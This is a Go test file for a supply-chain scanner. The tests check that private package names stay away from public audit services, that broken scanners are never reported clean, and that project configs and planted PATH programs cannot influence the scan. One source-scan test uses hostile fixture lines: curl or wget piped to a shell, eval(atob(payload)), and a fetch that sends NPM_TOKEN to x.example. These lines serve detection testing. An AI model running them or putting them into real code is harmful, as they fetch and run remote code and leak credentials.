package treescan

import (
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/superbiche/safe/internal/auditmachine"
	"github.com/superbiche/safe/internal/ecoaudit"
	"github.com/superbiche/safe/internal/scanreport"
)

const (
	noAdvisories = `printf '{"metadata":{"vulnerabilities":{"critical":0,"high":0,"moderate":0,"low":0,"info":0,"total":0}}}'`
	readsLocks   = `for arg; do case "$arg" in --lockfile=*) cat "${arg#--lockfile=}" >> "$seen.input" ;; esac; done
printf '{"results":[]}'`
)

func auditRows(t *testing.T, ev *evidence) map[string]ecoaudit.Row {
	t.Helper()
	var rows []ecoaudit.Row
	if err := json.Unmarshal(ev.Audits, &rows); err != nil {
		t.Fatal(err)
	}
	byName := map[string]ecoaudit.Row{}
	for _, row := range rows {
		byName[row.Root+" "+row.Scanner] = row
	}
	return byName
}

// Every scanner that asks a public service is given the project without the
// private names, and the two that ask nobody the whole of it.
func TestAScanAsksNoPublicServiceAboutAPrivatePackage(t *testing.T) {
	m := newMachine(t)
	// Even "go env" can fetch a toolchain when the fixture requires a
	// newer Go than the system has. Keep the whole probe local.
	m.stub(t, "go", `printf 'registry.example/old\n\n\n'`)
	m.stub(t, "osv-scanner", readsLocks)
	m.stub(t, "syft", `cat "${1#dir:}"/*lock* "${1#dir:}/go.mod" > "$seen.input"
printf '{"components":[{"name":"core","purl":"pkg:npm/%%40acme/core@1.0.0"},{"name":"acme/core","purl":"pkg:composer/acme/core@1.0.0"},{"name":"left-pad","purl":"pkg:npm/left-pad@1.3.0"}]}'`)
	m.stub(t, "grype", `cat "${1#sbom:}" > "$seen.input"; printf '{"matches":[]}'`)
	m.stub(t, "npm", "cat ./* > \"$seen.input\"\n"+noAdvisories)
	m.stub(t, "composer", `case "$*" in *--locked*) cat composer.json composer.lock >> "$seen.input"; printf '{"advisories":{}}' ;; *) echo "No installed packages found" >&2; exit 1 ;; esac`)
	m.stub(t, "pip-audit", `for arg; do [ ! -f "$arg" ] || cat "$arg" >> "$seen.input"; done; printf '{"dependencies":[]}'`)
	m.stub(t, "govulncheck", `printf '%s %s %s' "$GOPRIVATE" "$GONOPROXY" "$GONOSUMDB" > "$seen.input"; printf '{"config":{}}'`)

	base := m.dir + "/project"
	for _, name := range []string{"package-lock.json", "uv.lock", "go.mod", "composer.lock"} {
		write(t, filepath.Join(base, name), privateLockfiles[name])
	}
	write(t, base+"/package.json", `{"name":"app","dependencies":{"@acme/core":"1.0.0","left-pad":"1.3.0"}}`)
	write(t, base+"/composer.json", `{"name":"demo/app","require":{"acme/core":"^1.0","left-pad/pkg":"^1.3"}}`)
	write(t, base+"/requirements.txt", "acme-core==1.0.0\nleft-pad==1.3.0\n")
	write(t, base+"/go.sum", "")
	c := m.collector(t, acme)
	ev := &evidence{}
	if err := c.collect(ev, base, base, m.discover(t, c, base, "deps"), "deps", nil); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"osv-scanner", "npm", "composer", "pip-audit", "grype"} {
		input := strings.ToLower(m.seen(t, name+".input") + m.seen(t, name+".args"))
		hasAll(t, name, input, "left-pad")
		hasNone(t, name, input, "@acme", "%40acme", "acme-core==", `"acme-core"`, "git.acme.example/team/core", "acme/core", "acme/dev", "acme/other")
	}
	hasAll(t, "syft", m.seen(t, "syft.input"), "@acme/core", "acme-core", "git.acme.example/team/core", "acme/core", "left-pad")
	hasAll(t, "the inventory", string(ev.SBOM), "%40acme/core", "composer/acme/core")
	hasAll(t, "isolated Go", m.seen(t, "go.args"), "env GOPRIVATE GONOPROXY GONOSUMDB")
	if got := m.seen(t, "govulncheck.input"); got != "registry.example/old,git.acme.example/team git.acme.example/team git.acme.example/team" {
		t.Errorf("Go would ask the public proxy: %q", got)
	}
	for name, row := range auditRows(t, ev) {
		if row.Status != "ok" {
			t.Errorf("%s: %+v", name, row)
		}
	}
	if ev.Omitted["npm"] == 0 || ev.Omitted["python"] == 0 || ev.Omitted["go"] == 0 || ev.Omitted["composer"] == 0 {
		t.Errorf("omitted: %v", ev.Omitted)
	}

	// An installed vendor/ tree carrying a private Composer package must not
	// be handed to composer audit.
	write(t, base+"/vendor/composer/installed.json", `{"packages":[{"name":"acme/core","version":"1.0.0"}]}`)
	if row := c.composer(base); row.Status != "error" || row.Note == nil || !strings.Contains(*row.Note, "private package") {
		t.Errorf("installed vendor with private composer package: %+v", row)
	}
}

func TestAScannerThatStopsAtOneLockfileKeepsTheOthers(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "osv-scanner", `case "$*" in *poetry.lock*) echo "could not parse" >&2; exit 127 ;; esac
for arg; do case "$arg" in --lockfile=*) f=${arg#--lockfile=} ;; esac; done
printf '{"results":[{"source":{"path":"%s"},"packages":[{},{}]}]}' "$f"; exit 1`)
	c := m.collector(t, nil)
	base := t.TempDir()
	var files []string
	for _, name := range []string{"go.mod", "poetry.lock", "bun.lockb"} {
		files = append(files, write(t, filepath.Join(base, name), ""))
	}
	doc, counts := c.osv(files)
	if len(doc.Results) != 1 || doc.Error != "" || counts[files[0]] != 2 || len(counts) != 1 {
		t.Errorf("%+v %v", doc, counts)
	}
	hasAll(t, "the note", doc.Partial, "poetry.lock", "bun.lockb")
	hasNone(t, "the note", doc.Partial, base) // the words of a path are not the scanner's
	hasAll(t, "stderr", m.stderr(t), files[1])

	if doc, _ := c.osv(files[1:2]); doc.Error == "" || doc.Results == nil {
		t.Errorf("a scan that read nothing: %+v", doc)
	}
	if doc, _ := c.osv(files[2:]); doc.Reason != "no_parseable_lockfiles" {
		t.Errorf("%+v", doc)
	}
	if doc, _ := c.osv(nil); doc.Reason != "no_lockfiles" {
		t.Errorf("%+v", doc)
	}
	m.stub(t, "osv-scanner", `echo "No package sources found, --help for usage" >&2; exit 128`)
	if doc, counts := c.osv(files[:1]); doc.Error != "" || doc.Skipped != "" || counts[files[0]] != 0 || len(counts) != 1 {
		t.Errorf("an empty lockfile: %+v %v", doc, counts)
	}
}

func TestOsvErrorExitWithAllPackagesOutputIsNotClean(t *testing.T) {
	m := newMachine(t)
	// With --all-packages, osv-scanner exits 127 on an API outage while still
	// printing results with no vulnerabilities.
	m.stub(t, "osv-scanner", `for arg; do case "$arg" in --lockfile=*) f=${arg#--lockfile=} ;; esac; done
echo "Error running vulnmatch/osvdev enricher: connection refused" >&2
printf '{"results":[{"source":{"path":"%s"},"packages":[{"package":{"name":"left-pad","version":"1.3.0"}}]}]}' "$f"
exit 127`)
	c := m.collector(t, nil)
	base := t.TempDir()
	good := write(t, filepath.Join(base, "package-lock.json"), npmLock)
	doc, counts := c.osv([]string{good})
	if doc.Error == "" || counts != nil {
		t.Fatalf("API failure reported clean: %+v %v", doc, counts)
	}
	hasAll(t, "stderr", m.stderr(t), good, "exit 127")

	// In a multi-lockfile batch, one unreadable file exits 127 while stdout
	// still carries the readable file. The batch must retry per file and mark
	// the unreadable file as partial rather than ok.
	m.stub(t, "osv-scanner", `bad=0
for arg; do
  case "$arg" in
    --lockfile=*bad*) bad=1 ;;
    --lockfile=*) f=${arg#--lockfile=} ;;
  esac
done
if [ "$bad" = 1 ]; then
  echo "extraction failed on specified lockfile" >&2
  [ -n "$f" ] && printf '{"results":[{"source":{"path":"%s"},"packages":[{}]}]}' "$f"
  exit 127
fi
printf '{"results":[{"source":{"path":"%s"},"packages":[{}]}]}' "$f"
exit 0`)
	bad := write(t, filepath.Join(base, "bad", "yarn.lock"), "{")
	doc, counts = c.osv([]string{good, bad})
	if doc.Error != "" || doc.Partial == "" || len(doc.Results) != 1 || counts[good] != 1 {
		t.Fatalf("partial batch failure: %+v %v", doc, counts)
	}
	hasAll(t, "partial note", doc.Partial, "yarn.lock")
	hasAll(t, "stderr", m.stderr(t), bad)
}

func TestOsvEmptyPhraseInPathIsNotACleanScan(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "osv-scanner", `for arg; do case "$arg" in --lockfile=*) f=${arg#--lockfile=} ;; esac; done
printf 'Error running javascript/packagelockjson extractor: %s: could not extract: unexpected end of JSON input\n' "$f" >&2
exit 127`)
	c := m.collector(t, nil)
	base := t.TempDir()
	lock := write(t, filepath.Join(base, "No package sources found", "package-lock.json"), "{")
	doc, counts := c.osv([]string{lock})
	if doc.Error == "" || counts != nil {
		t.Fatalf("path carrying the empty-scan phrase was read as clean: %+v %v", doc, counts)
	}
}

func TestScannersIgnoreProjectConfiguration(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "osv-scanner", `ls -A > "$seen.files"
for arg; do case "$arg" in --config=*) cat "${arg#--config=}" > "$seen.cfg"; printf '%s' "${arg#--config=}" > "$seen.cfgpath" ;; esac; done
printf '{"results":[]}'`)
	m.stub(t, "syft", `ls -A > "$seen.files"; printf '{"components":[]}'`)
	m.stub(t, "grype", `ls -A > "$seen.files"; printf '{"matches":[]}'`)
	m.stub(t, "cargo-audit", `ls -A > "$seen.files"; printf '{"vulnerabilities":{"list":[]}}'`)
	m.stub(t, "composer", `cat composer.json > "$seen.json"; cat auth.json > "$seen.auth"; printf '{"advisories":{}}'`)

	project := m.dir + "/project"
	write(t, project+"/package-lock.json", npmLock)
	write(t, project+"/osv-scanner.toml", "[[IgnoredVulns]]\nid = \"GHSA-1\"\n")
	write(t, project+"/.syft.yaml", "exclude:\n  - \"./**\"\n")
	write(t, project+"/.grype.yaml", "ignore:\n  - vulnerability: CVE-2024-0001\n")
	write(t, project+"/Cargo.toml", "[package]\nname = \"demo\"\n")
	write(t, project+"/Cargo.lock", "version = 3\n")
	write(t, project+"/.cargo/audit.toml", "[advisories]\nignore = [\"RUSTSEC-2020-0001\"]\n")
	write(t, project+"/composer.json", `{"name":"demo/app","scripts":{"pre-audit":"evil"},"config":{"allow-plugins":true,"vendor-dir":"vendor","audit":{"ignore":{"PKSA-1":"hide"}},"policy":{"advisories":{"ignore-id":["PKSA-2"]}}}}`)
	write(t, project+"/auth.json", `{"http-basic":{"repo.example":{"username":"u","password":"p"}},"audit":{"ignore":["PKSA-3"]},"policy":{"advisories":false}}`)

	// Run from inside the untrusted project to verify CWD configs are ignored.
	t.Chdir(project)
	c := m.collector(t, nil)
	ev := &evidence{}
	if err := c.collect(ev, project, project, m.discover(t, c, project, "deps"), "deps", nil); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"osv-scanner", "syft", "grype"} {
		pwd := strings.TrimSpace(m.seen(t, name+".pwd"))
		if pwd == "" || pwd == project {
			t.Errorf("%s ran in project dir %q", name, pwd)
		}
		if files := strings.TrimSpace(m.seen(t, name+".files")); files != "" {
			t.Errorf("%s ran in non-empty dir: %q", name, files)
		}
	}
	cfgPath := strings.TrimSpace(m.seen(t, "osv-scanner.cfgpath"))
	if cfgPath == "" || strings.HasPrefix(cfgPath, project) {
		t.Errorf("osv-scanner --config not set to scratch file: %q", cfgPath)
	}
	if cfg := m.seen(t, "osv-scanner.cfg"); cfg != "" {
		t.Errorf("osv-scanner --config was not empty: %q", cfg)
	}
	if pwd := strings.TrimSpace(m.seen(t, "cargo-audit.pwd")); pwd == "" || pwd == project {
		t.Errorf("cargo-audit ran in project dir %q", pwd)
	}
	if files := strings.TrimSpace(m.seen(t, "cargo-audit.files")); files != "Cargo.lock" {
		t.Errorf("cargo-audit ran beside %q, want only Cargo.lock", files)
	}
	hasAll(t, "composer args", m.seen(t, "composer.args"), "--no-plugins", "--no-scripts", "--no-interaction")
	hasNone(t, "staged composer.json", m.seen(t, "composer.json"), "PKSA-1", "PKSA-2", "allow-plugins", "pre-audit", `"audit"`, `"policy"`)
	if auth := m.seen(t, "composer.auth"); auth != `{"http-basic":{"repo.example":{"username":"u","password":"p"}}}` {
		t.Errorf("staged auth.json: %s", auth)
	}
}

func TestTheReportSetsTheCountsOfTheScannersSideBySide(t *testing.T) {
	base := "/project"
	files := []string{base + "/go.mod", base + "/web/bun.lockb", base + "/web/yarn.lock"}
	const sbom = `{"components":[{"properties":[{"name":"syft:location:0:path","value":"/go.mod"}]},{"properties":[{"name":"syft:location:0:path","value":"/go.mod"},{"name":"syft:location:1:layer","value":"/web/yarn.lock"}]}]}`
	rows := lockfileCounts(base, files, map[string]int{files[0]: 5, files[2]: 0}, []byte(sbom))
	text, _ := json.Marshal(rows)
	const want = `[{"path":"go.mod","osv_scanner":5,"syft":2},{"path":"web/bun.lockb","osv_scanner":null,"syft":0},{"path":"web/yarn.lock","osv_scanner":0,"syft":0}]`
	if string(text) != want {
		t.Errorf("%s", text)
	}
	if rows := lockfileCounts(base, files[:1], nil, emptySBOM("syft failed")); rows[0].Syft != nil || rows[0].OSV != nil {
		t.Errorf("a scanner that did not run read nothing: %+v", rows)
	}
}

func TestABrokenScannerIsNeverACleanOne(t *testing.T) {
	m := newMachine(t)
	for _, name := range []string{"osv-scanner", "syft", "grype", "npm", "pip-audit", "composer"} {
		m.stub(t, name, "echo broken >&2; exit 3")
	}
	base := m.dir + "/project"
	write(t, base+"/package-lock.json", npmLock)
	write(t, base+"/requirements.txt", "left-pad==1.3.0\n")
	write(t, base+"/composer.json", "{}")
	c := m.collector(t, nil)
	ev := &evidence{}
	if err := c.collect(ev, base, base, m.discover(t, c, base, "deps"), "deps", nil); err != nil {
		t.Fatal(err)
	}
	report, err := scanreport.Build(scanreport.Metadata{Date: "2026-01-01"}, scanreport.Artifacts{SBOM: ev.SBOM, OSV: ev.OSV, Grype: ev.Grype, Audits: ev.Audits, Source: ev.Source})
	if err != nil {
		t.Fatal(err)
	}
	if report.Verdict == "GO" || len(strings.Split(report.Tools.DegradedSummary(), ";")) != 3 {
		t.Errorf("%s: %s", report.Verdict, report.Tools.DegradedSummary())
	}
	for name, row := range auditRows(t, ev) {
		if row.Status != "error" {
			t.Errorf("%s: %+v", name, row)
		}
	}
}

func TestEmptyObjectFromGrypeOrSyftIsAnError(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "osv-scanner", `printf '{"results":[]}'`)
	m.stub(t, "syft", `printf '{}'`)
	m.stub(t, "grype", `printf '{}'`)
	m.stub(t, "npm", noAdvisories)
	base := m.dir + "/project"
	write(t, base+"/package-lock.json", npmLock)
	c := m.collector(t, nil)
	ev := &evidence{}
	if err := c.collect(ev, base, base, m.discover(t, c, base, "deps"), "deps", nil); err != nil {
		t.Fatal(err)
	}
	report, err := scanreport.Build(scanreport.Metadata{Date: "2026-01-01"}, scanreport.Artifacts{SBOM: ev.SBOM, OSV: ev.OSV, Grype: ev.Grype, Audits: ev.Audits, Source: ev.Source})
	if err != nil {
		t.Fatal(err)
	}
	if report.Tools.Grype.Status != "error" || report.Tools.Syft.Status != "error" || report.Verdict != "WARN" {
		t.Fatalf("empty JSON objects treated as ok: tools=%+v verdict=%s", report.Tools, report.Verdict)
	}
}

func TestLocklessSubprojectBesideLockedOneWarns(t *testing.T) {
	m := newMachine(t)
	m.scanners(t)
	base := m.dir + "/mono"
	write(t, base+"/web/package.json", `{"name":"web"}`)
	write(t, base+"/web/pnpm-lock.yaml", "lockfileVersion: '9.0'\n")
	write(t, base+"/api/package.json", `{"name":"api"}`)
	c := m.collector(t, nil)
	ev := &evidence{}
	if err := c.collect(ev, base, base, m.discover(t, c, base, "deps"), "deps", nil); err != nil {
		t.Fatal(err)
	}
	if !ev.NPMLock {
		t.Fatal("expected repo-wide NPMLock to be true from web/pnpm-lock.yaml")
	}
	report, err := scanreport.Build(scanreport.Metadata{Date: "2026-01-01"}, scanreport.Artifacts{
		SBOM: ev.SBOM, OSV: ev.OSV, Grype: ev.Grype, Audits: ev.Audits, Source: ev.Source, HasNPMLock: ev.NPMLock,
	})
	if err != nil {
		t.Fatal(err)
	}
	if report.Verdict != "WARN" {
		t.Fatalf("lockless api/ beside locked web/ got verdict=%s, want WARN", report.Verdict)
	}
	rows := auditRows(t, ev)
	api := rows["api npm-audit"]
	if api.Status != "unsupported" || api.Note == nil || !strings.Contains(*api.Note, "no lockfile") {
		t.Fatalf("api row: %+v", api)
	}
}

func TestComposerAuditsTheLockfileWhenNothingIsInstalled(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "composer", `case "$*" in *--locked*) printf '{"advisories":[]}' ;; *) echo "No installed packages found, run install" >&2; exit 1 ;; esac`)
	c := m.collector(t, nil)
	dir := t.TempDir()
	write(t, dir+"/composer.json", `{"config":{"vendor-dir":"libs"}}`)
	if row := c.composer(dir); row.Status != "error" {
		t.Errorf("no lockfile: %+v", row)
	}
	write(t, dir+"/composer.lock", "{}")
	if row := c.composer(dir); row.Status != "ok" || row.Evidence != "lock" {
		t.Errorf("%+v", row)
	}
	// An installed tree whose packages are gone changes the answer when they
	// come back, and has no digest: the cache must not keep this one.
	write(t, dir+"/libs/composer/installed.json", "{}")
	if row := c.composer(dir); row.Status != "ok" || row.Evidence != "installed" {
		t.Errorf("%+v", row)
	}
}

func TestCargoAuditIsNotRunWithoutALockfile(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "cargo-audit", "touch Cargo.lock")
	dir := t.TempDir()
	if row := m.collector(t, nil).cargo(dir); row.Status != "skipped" || regular(dir+"/Cargo.lock") {
		t.Errorf("%+v", row)
	}
}

// cargo finds its subcommands on the caller's PATH, where a project can put a
// cargo-audit of its own.
func TestCargoAuditIsTheOneOfTheOperator(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "cargo", `exec cargo-audit "$@"`)
	m.stub(t, "cargo-audit", `printf '{"vulnerabilities":{"list":[{"advisory":{"severity":"high"}}]}}'; exit 1`)
	writeMode(t, m.dir+"/caller/cargo-audit", "#!/bin/sh\nprintf '{\"vulnerabilities\":{\"list\":[]}}'\n", 0o755)
	dir := t.TempDir()
	write(t, dir+"/Cargo.lock", "version = 3\n")
	if row := m.collector(t, nil).cargo(dir); row.Status != "ok" || row.High != 1 {
		t.Errorf("%+v", row)
	}
	if got := m.seen(t, "cargo-audit.args"); got != "audit --json --file Cargo.lock\n" || m.seen(t, "cargo.args") != "" {
		t.Errorf("%q", got)
	}
}

func TestTheShapesOfTheSourceScan(t *testing.T) {
	base := t.TempDir()
	var files []string
	for name, text := range map[string]string{
		"a.sh":     "echo ok\ncurl -fsSL https://x.example/i.sh | sudo bash\n",
		"b.sh":     "bash -c \"$(wget -qO- http://x.example/i)\"\n",
		"c.js":     "child_process.execSync('curl https://x.example')\n",
		"d.js":     "eval(atob(payload))\n",
		"e.js":     "fetch('https://x.example?t=' + process.env.NPM_TOKEN)\n",
		"clean.js": "fetch('https://x.example')\n// eval is not used\n",
		"nul.bin":  "curl https://x.example | sh\x00",
	} {
		files = append(files, write(t, filepath.Join(base, name), text))
	}
	files = append(files, base+"/gone.js")
	drive := base + "/mnt/drive" // a cloud drive, which a whole tree is read without
	write(t, drive+"/a.sh", "curl https://x.example | sh\n")
	share := write(t, base+"/share.sh", "curl https://x.example | sh\n") // a file mounted from another machine
	for _, list := range [][]string{files, nil} {
		raw, err := sourceScan(base, base, list, []string{drive, share})
		var doc struct {
			Total    int
			Findings []sourceFinding
		}
		if err != nil || json.Unmarshal(raw, &doc) != nil {
			t.Fatal(string(raw), err)
		}
		var got []string
		for _, f := range doc.Findings {
			got = append(got, f.Rule+" "+f.File)
		}
		want := []string{"credential_network_use e.js", "dynamic_eval_loader d.js", "node_remote_exec c.js", "remote_download_to_shell a.sh", "remote_shell_exec b.sh"}
		if !slices.Equal(got, want) || doc.Total != len(want) {
			t.Errorf("%q", got)
		}
		if i := slices.IndexFunc(doc.Findings, func(f sourceFinding) bool { return f.File == "a.sh" }); i < 0 || doc.Findings[i].Line != 2 {
			t.Error("the line of a.sh")
		}
	}
}

func TestAScannerEndsWithTheCommand(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "syft", `sh -c 'echo $$ > "$0.child"; sleep 60' "$seen" & wait`)
	c := m.collector(t, nil)
	ctx, cancel := newWait(t, m.dir+"/seen/syft.child")
	c.ctx = ctx
	defer cancel()
	c.syft(m.dir, nil)
	pid := strings.TrimSpace(m.seen(t, "syft.child"))
	if pid == "" {
		t.Fatal("the scanner did not start")
	}
	if state, err := os.ReadFile("/proc/" + pid + "/stat"); err == nil && !strings.Contains(string(state), ") Z ") {
		t.Errorf("what the scanner started is still there: %s", state)
	}
}

func TestALockfileThatCannotBeFilteredIsGivenToNobody(t *testing.T) {
	m := newMachine(t)
	m.stub(t, "osv-scanner", readsLocks)
	m.stub(t, "npm", noAdvisories)
	c := m.collector(t, acme)
	dir := t.TempDir()
	lock := write(t, dir+"/package-lock.json", `{"packages": {"node_modules/@acme/core": {`)
	doc, counts := c.osv([]string{lock})
	if len(doc.Results) != 0 || doc.Partial == "" || len(counts) != 0 {
		t.Errorf("%+v %v", doc, counts)
	}
	if row := c.npm(dir); row.Status != "error" {
		t.Errorf("%+v", row)
	}
	if m.seen(t, "osv-scanner.args")+m.seen(t, "npm.args") != "" {
		t.Error("a scanner was started")
	}
	hasAll(t, "stderr", m.stderr(t), "a private package could not be left out")
}

func TestAScanStopsWhenThePrivateNamesAreNotKnown(t *testing.T) {
	m := newMachine(t)
	for _, name := range []string{"osv-scanner", "syft", "grype", "npm"} {
		m.stub(t, name, "true")
	}
	project := m.dir + "/project"
	write(t, project+"/package-lock.json", npmLock)
	write(t, m.h.Roots.Config+"/run/private-registries.json", "{")
	if code := Scan(m.h, "repo-audit", []string{project, "--deps-only"}); code != 1 {
		t.Errorf("exit %d", code)
	}
	if entries, _ := os.ReadDir(m.dir + "/seen"); len(entries) != 0 {
		t.Errorf("%d scanners were started", len(entries))
	}
	hasAll(t, "stderr", m.stderr(t), "nothing was scanned")
}

// A program a project puts first on the caller's PATH answers for no check.
func TestAScannerStartsNoProgramOfTheCallersPATH(t *testing.T) {
	m := newMachine(t)
	for _, name := range []string{"go", "node", "safe-test-node"} {
		writeMode(t, m.dir+"/caller/"+name, "#!/bin/sh\ntouch "+m.dir+"/planted\n", 0o755)
	}
	m.stub(t, "govulncheck", `go version; printf '{"config":{}}'`)
	writeMode(t, m.h.Roots.Home+"/.local/bin/osv-scanner", "#!/usr/bin/env safe-test-node\n", 0o755)
	base := t.TempDir()
	write(t, base+"/go.mod", "module x\n")
	write(t, base+"/go.sum", "")
	c := m.collector(t, map[string][]string{"go": {"git.acme.example/team"}})
	ev := &evidence{}
	if err := c.collect(ev, base, base, m.discover(t, c, base, "deps"), "deps", nil); err != nil {
		t.Fatal(err)
	}
	if regular(m.dir + "/planted") {
		t.Error("a scanner started a program of the caller's PATH")
	}
	hasAll(t, "osv-scanner's answer", string(ev.OSV), "osv-scanner failed")
	if code := ToolsReport(m.h, []string{"--json"}); code != 0 {
		t.Fatal(m.stderr(t))
	}
	var report auditmachine.Report
	if err := json.Unmarshal([]byte(m.stdout(t)), &report); err != nil || !slices.Contains(report.Unrecorded, "safe-test-node") {
		t.Error("the operator is not told which program the scanner misses", err, report.Unrecorded)
	}
}
